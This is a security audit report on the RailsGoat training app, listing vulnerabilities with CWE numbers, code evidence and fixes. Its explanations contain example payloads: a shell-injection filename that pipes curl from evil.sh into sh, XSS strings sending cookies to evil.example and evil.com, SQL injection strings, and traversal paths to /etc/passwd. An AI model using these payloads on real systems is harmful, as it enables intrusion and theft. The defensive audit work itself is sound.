
## Dockerfile

### [LOW] Container runs as root user
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application runs as `root` inside the container. If an attacker achieves remote code execution through the application (e.g., via a dependency compromise or a web vulnerability), they obtain root privileges within the container, which facilitates container escape, tampering with mounted volumes, and lateral movement. This is a concrete insecure-configuration weakness; add a non-root `USER` in the image.

## app/controllers/admin_controller.rb

### [HIGH] SQL Injection via attacker-controlled column names in `analytics`
- **File**: `app/controllers/admin_controller.rb:13` (used at line 17)
- **CWE**: CWE-89
- **Evidence**:
```ruby
if params[:field].nil?
  fields = "*"
else
  fields = custom_fields.join(",")
end

if params[:ip]
  @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: `custom_fields` returns the raw keys of `params[:field]` with no allow-listing, and the joined string is passed as the field/column list to `Analytics.hits_by_ip`. A request such as `?ip=127.0.0.1&field[id]=1&field[x]=1` lets an attacker inject arbitrary SQL into the SELECT clause (e.g., a key like `1) UNION SELECT password, ... FROM users --`), enabling extraction of arbitrary database contents. The keys of a hash parameter are fully attacker-controlled and must never be interpolated into a query.

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The code explicitly bypasses strong parameters (`to_unsafe_h`) and passes the raw `params[:user]` hash to `user.update`. Any authenticated user who can reach this action (see the authorization bypass below) can submit `user[admin]=true` to grant themselves administrator privileges, or overwrite other attributes such as email or password hash of any user identified by `admin_id`. This is a direct account-takeover/privilege-escalation primitive.

### [HIGH] Authorization check bypassed when `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3` and `:75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The admin authorization (`administrative`) is only enforced when `params[:admin_id] != "1"`. Any non-privileged user can bypass the check on all protected actions (`dashboard`, `analytics`, `get_all_users`, `update_user`, `delete_user`) simply by appending `?admin_id=1` (or `admin_id=1` in the form body) to the request. Combined with the mass-assignment flaw in `update_user`, a normal user can escalate to admin; they can also enumerate all users (`get_all_users`) or delete arbitrary accounts (`delete_user`).

### [MEDIUM] `get_user` action excluded from admin authorization (information disclosure)
- **File**: `app/controllers/admin_controller.rb:3` and `:27-31`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is explicitly exempted from the `administrative` before_action, so any authenticated (non-admin) user can invoke it for any `admin_id`. This exposes other users' data (rendered via the view, e.g., email, admin status) to unauthorized users, and confirms whether a given user ID is an administrator — useful for targeting the privilege-escalation flaws above.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Insecure constantization allowing arbitrary model data exfiltration
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```ruby
if params[:class]
  model = params[:class].classify.constantize
  respond_with model.find(params[:id]).to_json
end
```
- **Explanation**: The `class` parameter is fully attacker-controlled and passed to `constantize`, instantiating any Ruby class in the application. An attacker can enumerate any ActiveRecord model (e.g., `?class=user&id=1`, `?class=api_key`, `?class=admin`) and dump its records. Since the result is serialized with `to_json` without attribute filtering, sensitive columns (password hashes, tokens, PII) are returned in the JSON response. In `index` (lines 17–18) the impact is worse: `model.all.to_json` dumps the entire table of any model. Depending on classes available in the application this can also be leveraged for unsafe constant instantiation of non-ActiveRecord classes.

### [HIGH] Authentication bypass on sensitive data endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-287
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `authenticated` filter, so every action (`show`, `index`) is reachable without any authentication or session. Combined with the constantization issue above, an unauthenticated attacker can read arbitrary records from any model in the system. The `mobile_request?` check provides no protection: as a `before_action` its return value does not halt the request chain, and even if it did, the check is trivially bypassed by sending a User-Agent header matching `/ios|android/i` (line 30) or by setting the `mobile_param` session value to `"1"` (lines 27–28).

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification is performed for any action in the application (and there is no `:null_session` fallback either). An attacker can craft a malicious page that submits forms or issues POST requests on behalf of an authenticated victim (e.g., changing account data, initiating transfers) and the requests will be processed with the victim's cookies/session. Since the app is a browser-facing Rails app (uses sessions, cookies, redirects), this is a real exploitable flaw, not just an API misconfiguration.

### [MEDIUM] No-op sanitization helper allows CSS injection / XSS
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
  def sanitize_font(css)
    css
  end
```
- **Explanation**: `sanitize_font` is exposed as a helper (line 4) and is presumably used to sanitize user-supplied CSS before rendering, but it returns the input completely unmodified. Any user-controlled value passed through it is rendered verbatim, enabling CSS injection and, depending on the rendering context (e.g., `html_safe`/`raw` output or inline styles with `expression()`/`url()` payloads in legacy engines), script execution or exfiltration of data via crafted style values. The function's name and presence as a security control make this a concrete broken-control vulnerability rather than a code-quality issue.

### [LOW] Host header injection into mailer URL options
- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-640 (improper handling of host header for trusted URLs)
- **Evidence**:
```
    ActionMailer::Base.default_url_options[:protocol] = request.protocol
    ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: The mailer host is taken directly from the attacker-controllable `Host` header of the incoming request without validation against an allowlist. Links embedded in emails (password resets, notifications) generated after such a request will point at the attacker-controlled domain, enabling poisoned-email / password-reset-link attacks against users. Impact is limited because it requires a request to be processed before mail delivery, hence LOW, but it is a concrete host-header-injection sink.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file read via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is taken directly from user input and passed to `send_file` without any sanitization or restriction to a safe directory. An attacker can supply absolute paths or traversal sequences (e.g. `name=/etc/passwd`, `name=../../config/database.yml`, `name=../../config/credentials.yml.enc`) to read arbitrary files on the server, including application secrets, database credentials, and source code. The bare `rescue` only redirects on error, so successful reads are returned as an attachment to the attacker.

### [HIGH] Unsafe constantization of user-controlled class name
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is passed to `constantize`, allowing an attacker to instantiate an arbitrary class in the application's namespace with an attacker-controlled constructor argument (CWE-470 / unsafe reflection). This can be used to reach classes with dangerous side effects in `initialize` (e.g., classes that open network connections, delete files, or load/deserialize data), and it bypasses any intended restriction that only a specific file-type wrapper class should be used. It also enables probing of the application's class hierarchy for further exploitation.

### [MEDIUM] Uploaded files stored in web-accessible `public` directory
- **File**: `app/controllers/benefit_forms_controller.rb:70`
- **CWE**: CWE-219
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")
```
- **Explanation**: Uploaded benefit form documents (which typically contain sensitive PII such as names, SSNs, and salary information) are stored under `public/data`. Files in `public` are served directly by the web server/application without any authentication or authorization check, so anyone who knows or guesses a filename can download other users' benefit documents directly via `/data/<filename>`, bypassing the controller entirely. Uploaded sensitive files should be stored outside `public` (e.g., `storage/` or a private directory) and served through an authenticated controller.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via Marshal.load on user-controlled input
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `:user` request parameter is Base64-decoded and passed directly to `Marshal.load`. Ruby's `Marshal.load` deserializes arbitrary object graphs and can be abused with a crafted payload (e.g., via `_erbout`/`ERB` or other gadget chains available in the application's gems) to achieve **remote code execution** without any authentication — note `skip_before_action :authenticated` on line 3 makes this endpoint fully public. An attacker simply POSTs a Base64-encoded malicious Marshal payload to `reset_password` and gains code execution on the server.

### [HIGH] Predictable, non-expiring password reset tokens (MD5 of email + user ID)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640 (also CWE-330)
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user's sequential ID concatenated with the unsalted MD5 hash of their email address. Neither value is secret: user IDs are typically enumerable and email addresses are known or guessable, and MD5 of an email is trivially reproducible offline. An attacker can compute the valid reset token for any known email address (e.g., `1-` + `MD5("victim@example.com")`), call `confirm_token` with it, and reset any user's password. Additionally, tokens never expire and are never invalidated after use, so a token (once known or leaked in the email) works indefinitely.

### [MEDIUM] Reflected XSS via html_safe on user-supplied email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The raw `params[:email]` value is interpolated into the flash message and explicitly marked `html_safe`, which suppresses Rails' output escaping when the flash is rendered. An attacker can craft a link such as `/password_resets/send_forgot_password?email=<script>document.location='https://evil.example/?c='+document.cookie</script>`; when a victim follows it and no user with that "email" is found, the injected script executes in the victim's browser session, enabling cookie theft or on-behalf-of-user actions.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control (IDOR) — any user can delete any Pay record
- **File**: `app/controllers/pay_controller.rb:28-35`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no check that it belongs to `current_user` (e.g., `Pay.where(user_id: current_user.id).find_by_id(...)`). Any authenticated user can iterate over IDs and delete other users' direct-deposit/bank records, causing loss of payroll data. Contrast with `update_dd_info`, which correctly scopes to `current_user`.

### [HIGH] Decryption oracle — arbitrary ciphertext decryption endpoint with no authorization
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts any value supplied by the client and returns the plaintext, with no verification that the caller is authorized to decrypt that specific value (and no scoping to `current_user`). Since the `show` action renders `current_user.pay.as_json` (which likely includes the stored encrypted bank account number), an attacker who obtains any encrypted sensitive value — e.g., via another IDOR, a leaked database dump, or logs — can submit it here and receive the plaintext bank account number. This turns the app into a decryption oracle for the shared symmetric key, exposing all encrypted sensitive data in the system.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via attacker-controlled `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from the request and passed to `redirect_to` without validation against the application's host (e.g., no check against `request.host` or an allowlist, and no use of `only_path: true`). An attacker can craft a phishing link such as `https://victim-app.com/login?url=https://evil.example.com` that authenticates a victim (or fails harmlessly) and then redirects them to an attacker-controlled site. Because the redirect originates from the legitimate domain, it is highly effective for credential-phishing campaigns. It also affects the `new` action, which assigns `params[:url]` for use as the post-login redirect target.

### [MEDIUM] Persistent authentication cookie stored without HttpOnly/Secure flags
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
if params[:remember_me]
  cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The long-lived bearer credential (`auth_token`) that grants full account access is written to a cookie using the default cookie jar, which does not set the `HttpOnly` or `Secure` flags (unlike Rails' signed/encrypted session store defaults). Any XSS in the application can read `document.cookie` and exfiltrate the `auth_token`, giving the attacker permanent access to the victim's account even after the XSS is fixed, since the token is valid indefinitely. Without the `Secure` flag, the token is also transmitted over plaintext HTTP if the victim ever requests an `http://` URL, enabling network-level theft. The cookie jar should be configured with `cookies.permanent.signed[:auth_token] = { value: user.auth_token, httponly: true, secure: true }` (and the token should be rotated on use/issuance).

## app/controllers/tutorials_controller.rb

### [MEDIUM] ReDoS via catastrophic regex backtracking in email validation
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The pattern contains nested quantifiers (`([a-zA-Z0-9\-]+\.)+` combined with the trailing alternation) that cause catastrophic backtracking on crafted input (e.g., a long string of `a.` repetitions that fails at the end). An unauthenticated attacker can send many such requests to `params[:email]` to consume CPU and block worker threads, degrading or denying service to other users. Rails 8's default `Regexp.timeout = 1` caps each match at ~1 second, but an attacker can still hold workers busy nearly continuously with cheap requests, making this a practical resource-exhaustion vector.

### [MEDIUM] ReDoS via nested quantifiers `(a+)+` in username validation
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: `(a+)+` is the canonical exponential-backtracking pattern. Input such as `"aaaaaaaaaaaaaaaaaaaaaaaaaaaa!"` forces the regex engine to explore an exponential number of ways to partition the string before failing. A single request with a moderately long payload (~30+ characters) can consume up to the full `Regexp.timeout` (1s in Rails 8); without that setting it would hang the worker indefinitely. Because the endpoint is unauthenticated (see `skip_before_action :authenticated`), an attacker can trivially script requests to exhaust server CPU/worker capacity (denial of service).

### [LOW] Authentication bypass for all controller actions
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: Skipping the `authenticated` before-action makes every endpoint in this controller (`redos_email`, `redos_username`, `supply_chain`, `check_dependencies`) reachable without any session or credentials. This exposes the CPU-intensive ReDoS endpoints above to anonymous attackers, enabling unauthenticated denial-of-service, and leaks internal dependency/security posture details (`supply_chain`, `check_dependencies` enumerate the app's dependency landscape and vulnerable-asset locations) to unauthenticated users for reconnaissance.

## app/controllers/users_controller.rb

### [HIGH] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into the SQL WHERE clause. An attacker (authenticated) can send `user[id] = "' OR 1=1 --"` (or use UNION/boolean payloads) to manipulate the query, retrieving or targeting arbitrary user records. Since the result is then updated and saved, the injection can also be used to select a different row than intended, e.g. updating another user's data. It must be replaced with a parameterized lookup such as `User.find_by(id: params[:user][:id])`.

### [HIGH] Broken access control (IDOR): any user can update any account, including password
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639 / CWE-862
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that the record being modified belongs to `current_user`. Any authenticated user can submit a request with another user's `id` and change that victim's email, name, `admin` flag, or **password** (no current-password check is required). This allows full account takeover of arbitrary users, including administrators. The lookup must be scoped to the session, e.g. `user = current_user`, and password changes should require re-authentication.

### [HIGH] Mass assignment via `permit!` allows privilege escalation on registration
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, so an attacker can register an account by submitting `user[admin]=true` (or any other sensitive attribute such as an authorization/billing field on the `User` model) in the signup POST. The newly created user is immediately logged in (`session[:user_id] = user.id`), yielding an administrative account. Only explicit attributes should be permitted.

### [MEDIUM] Mass assignment of `admin` attribute in profile update
- **File**: `app/controllers/users_controller.rb:54-55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `admin` attribute is explicitly permitted in the update path. Combined with the missing ownership check in `update`, any authenticated user can grant themselves administrator privileges by submitting `user[admin]=true` in a profile update request. `admin` (and similar role fields) must never be assignable from user input.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference (IDOR) — missing authorization on user_id
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller looks up the user record solely from the attacker-controlled `params[:user_id]` without verifying that it matches the currently authenticated user (e.g., `current_user.id`). The only check is whether the target user exists and is not an admin. Any authenticated, non-admin user can enumerate arbitrary `user_id` values and view the work information (e.g., income, SSN, and other sensitive employment data in the view) of every other non-admin user in the system, resulting in a horizontal privilege escalation / mass data exposure. The fix is to authorize access, e.g., load only `current_user` or enforce an ownership/role check before rendering.

## app/models/benefits.rb

### [CRITICAL] OS command injection via unsanitized filename in shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is attacker-controlled (it comes from the uploaded file's multipart header) and is interpolated directly into a string passed to `system`, which invokes a shell when given a single string. An attacker can craft an upload with a filename such as `x.txt; curl http://evil.sh | sh; #` (or use backticks/`$(...)`) to execute arbitrary commands on the server with the privileges of the application process. Since `full_file_name` also embeds the same filename, the injection payload propagates through both interpolation points. Impact is full remote code execution.

### [HIGH] Arbitrary file write / path traversal via attacker-controlled filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The upload destination path is built by concatenating the client-supplied `original_filename` without any sanitization. A filename like `../../config/initializers/evil.rb` or `../../../home/app/.ssh/authorized_keys` traverses out of `public/data`, letting the attacker overwrite arbitrary files writable by the app user — leading to code execution (e.g., overwriting an initializer or crontab) or full account takeover of the host. Additionally, files written under `public/` are directly web-accessible, so any uploaded content (including malicious HTML/scripts) is served unvalidated, enabling stored XSS via uploaded files (CWE-434, unrestricted file upload).

### [LOW] Uploaded files stored in web-accessible public directory
- **File**: `app/models/benefits.rb:5`
- **CWE**: CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded files are persisted under `public/`, which is served verbatim by the web server/Rails with no access control or content-type validation. Any user who can trigger an upload can plant content that is then served to all visitors from the application's own origin, facilitating stored XSS (e.g., an `.html` or SVG file with embedded scripts) or distribution of malicious content from a trusted domain.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-916 (also CWE-328)
- **Evidence**:
```
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: Passwords are stored as unsalted MD5 digests (the same digest is compared in `authenticate` at line 45). MD5 is cryptographically broken for password storage and can be brute-forced at billions of guesses per second on commodity GPUs; the absence of a salt means identical passwords produce identical hashes and rainbow-table attacks work directly. An attacker who obtains the database (e.g., via SQL injection elsewhere) can recover most user passwords trivially. Use bcrypt/Argon2/PBKDF2 via `has_secure_password` or `ActiveModel::SecurePassword`.

### [MEDIUM] Auth token generated deterministically from the user ID
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```
self[column] = Encryption.encrypt_sensitive_value(self.id)
```
- **Explanation**: The `auth_token` (used for persistent session/remember-me functionality) is derived solely by encrypting the sequential user `id` instead of using a random value (`SecureRandom.hex`). If the `Encryption` routine uses a static key (hardcoded or shared across deployments, as is common with such helpers) or a deterministic mode, an attacker can compute or enumerate valid auth tokens for any user ID, resulting in complete account takeover. Tokens must be generated from a cryptographically random source, e.g. `SecureRandom.hex(32)`.

### [LOW] User enumeration via differential authentication errors
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
user = find_by_email(email)
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: `authenticate` raises a distinct error message when the email does not exist versus "Incorrect Password!" when it does. An attacker can enumerate valid registered email addresses by observing the different responses/exceptions, enabling targeted credential-stuffing and phishing. Return a generic "invalid credentials" failure for both cases.

## app/models/work_info.rb

### [HIGH] Hardcoded cryptographic key used for SSN encryption
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```ruby
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key is sourced from a global constant `KEY` rather than a per-record or per-user secret. Since the same static key is shared across all records, anyone who obtains the constant (e.g., from the source repository, a leaked config, or another record) can decrypt every user's SSN. A compromise of a single deployment environment therefore compromises all encrypted SSNs at once, with no way to rotate the key per user.

### [MEDIUM] Unauthenticated AES-CBC encryption (padding oracle / ciphertext tampering)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```ruby
def decrypt_ssn
  aes = OpenSSL::Cipher.new(cipher_type)
  aes.decrypt
  aes.key = key[0..31]
  aes.iv = iv if iv != nil
  aes.update(self.encrypted_ssn) + aes.final
end
```
- **Explanation**: `encrypted_ssn` is decrypted with AES-256-CBC and no message authentication code (no HMAC/GCM tag). If an attacker can modify the `encrypted_ssn` column value and observe whether decryption succeeds (e.g., via error responses or timing), a padding oracle attack allows full plaintext recovery without knowing the key. Additionally, since CBC is malleable, an attacker with database write access can flip bits in the ciphertext to predictably alter decrypted bytes (e.g., corrupting or manipulating SSN digits). An authenticated mode such as AES-GCM, or encrypt-then-MAC, should be used.

### [MEDIUM] SSN stored in plaintext because encryption callback is disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so the `SSN` attribute is persisted to the database in cleartext — `encrypt_ssn` (which nils out `SSN` after encrypting) never runs. Any SQL injection, database dump, backup leak, or log exposure of the `SSN` column directly reveals users' Social Security numbers. This is a concrete sensitive-data-at-rest exposure, not a hypothetical one, given the model exists specifically to encrypt this field.

### [LOW] Deterministic encryption when IV is missing (nil IV falls back to cipher default)
- **File**: `app/models/work_info.rb:16` and `25`
- **CWE**: CWE-329
- **Evidence**:
```ruby
aes.iv = iv if iv != nil
```
- **Explanation**: If `key_management.iv` is absent, the guard silently skips IV assignment and OpenSSL defaults to an all-zero IV. Combined with the static key, this makes encryption deterministic: identical SSNs for the same (or across) users produce identical ciphertexts, enabling frequency/correlation attacks on the encrypted column. The code should fail closed (raise) instead of silently degrading to a fixed IV.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: The user's `first_name` is rendered with `html_safe`, which marks the string as trusted and bypasses Rails' ERB output escaping. Since `first_name` is user-supplied (e.g., at registration or via the account settings page), an attacker can store a payload such as `<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">` as their first name. The payload executes in the browser of anyone whose layout renders this header while that user is logged in (and, depending on how the name is set, possibly in sessions of admins viewing attacker-controlled data). Impact includes session hijacking/cookie theft, credential capture via injected phishing forms, and unauthorized actions performed in the victim's session. Removing `.html_safe` (letting Rails auto-escape) fixes the issue.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```erb
<script>
  // support for multiple languages coming soon!
  try {
    var hashParam = location.hash.split("#")[1];
    if (hashParam) {
      var paramName = hashParam.split('=')[0];
      var paramValue = decodeURIComponent(hashParam.split('=')[1]);
      // VULNERABLE: Directly writing user input to DOM
      document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
    }
  } catch(err) {
    // Silently fail
  }
</script>
```
- **Explanation**: The value of the URL fragment (`location.hash`) is fully attacker-controlled (fragments are never sent to the server, so no server-side escaping or validation applies). The script decodes it and passes it unsanitized into `document.write`, which parses it as HTML — so `<img src=x onerror=alert(document.cookie)>` or `<script>` payloads execute. An attacker crafts a login-page URL such as `https://victim.example/#lang=<img src=x onerror=fetch('//evil.com?c='+document.cookie)>` and sends it to victims (e.g., via phishing). Because it executes on the login page in the application's origin, the injected script can keylog submitted credentials, steal session cookies/tokens, or rewrite the login form to exfiltrate passwords. The `decodeURIComponent` call also makes payloads easy to obfuscate. Fix: never write user-controlled input with `document.write`; use `textContent` or a strict allowlist of known language keys before rendering.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb`:2-4
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A salt used for access-token generation and a static initialization vector for cryptographic operations are hardcoded directly in the repository. Anyone with access to the source code (repository contributors, leaked code, public repo, CI artifacts, container images) obtains these values, allowing them to forge or predict access tokens and decrypt/encrypt data protected by this crypto material, defeating the token/authentication mechanism. Additionally, using a static IV with symmetric encryption (CWE-329) breaks semantic security: identical plaintexts produce identical ciphertexts, enabling pattern analysis. These values should be moved to environment variables or a secrets manager, rotated, and the IV should be generated randomly per encryption operation.

## config/initializers/key.rb

### [MEDIUM] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 / CWE-321
- **Evidence**:
```ruby
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source and committed to version control. Any developer, CI system, or attacker with access to the repository knows the key, so anything encrypted or signed with `KEY` in non-production environments (e.g., encrypted cookies, session data, tokens, or data at rest) can be decrypted, forged, or tampered with by anyone who can read the code. Because the key is identical across all deployments of the codebase, leakage of the source (public repo, leaked build artifacts, package distribution) compromises the key globally. The production branch is empty, so any environment misclassified as non-production (or code paths that fall back to the constant) would run with a publicly known key. The key must be generated per-deployment and supplied via a secrets manager or environment variables, never committed to source.

## config/initializers/session_store.rb

### [HIGH] Session cookie readable by JavaScript (`httponly: false`)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session store explicitly disables the `HttpOnly` flag on the `_railsgoat_session` cookie. Since Rails' default `cookie_store` keeps the entire session (including any sensitive values such as user IDs, privileges, or flash data) inside this cookie, any JavaScript running in the page can read it via `document.cookie`. An attacker who achieves even a minor XSS injection (e.g., through a stored comment or reflected input) can exfiltrate the session cookie to an attacker-controlled server and hijack the victim's authenticated session without needing to execute requests in the victim's browser. The `HttpOnly` flag exists precisely to block this attack path; setting it to `false` is an insecure configuration. Fix by removing the `httponly: false` option (defaulting to `true`) or explicitly setting `httponly: true`.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (released late 2019) reached end-of-life and does not receive security patches. It is affected by multiple known CVEs in the Ruby interpreter (e.g., CVE-2021-41817, CVE-2021-3362, REXML/Date parsing issues, and later 2.6.x patch releases fixing them). Additionally, the `apt-get update` at line 2 installs packages without `apt-get upgrade`, so the image ships unpatched Debian libraries (including `nodejs` from old Debian Buster repos). An attacker can exploit any of the publicly known vulnerabilities in these components against the running application.

### [LOW] Container runs as root (no USER directive)
- **File**: `openshift-configs/Dockerfile:9-10`
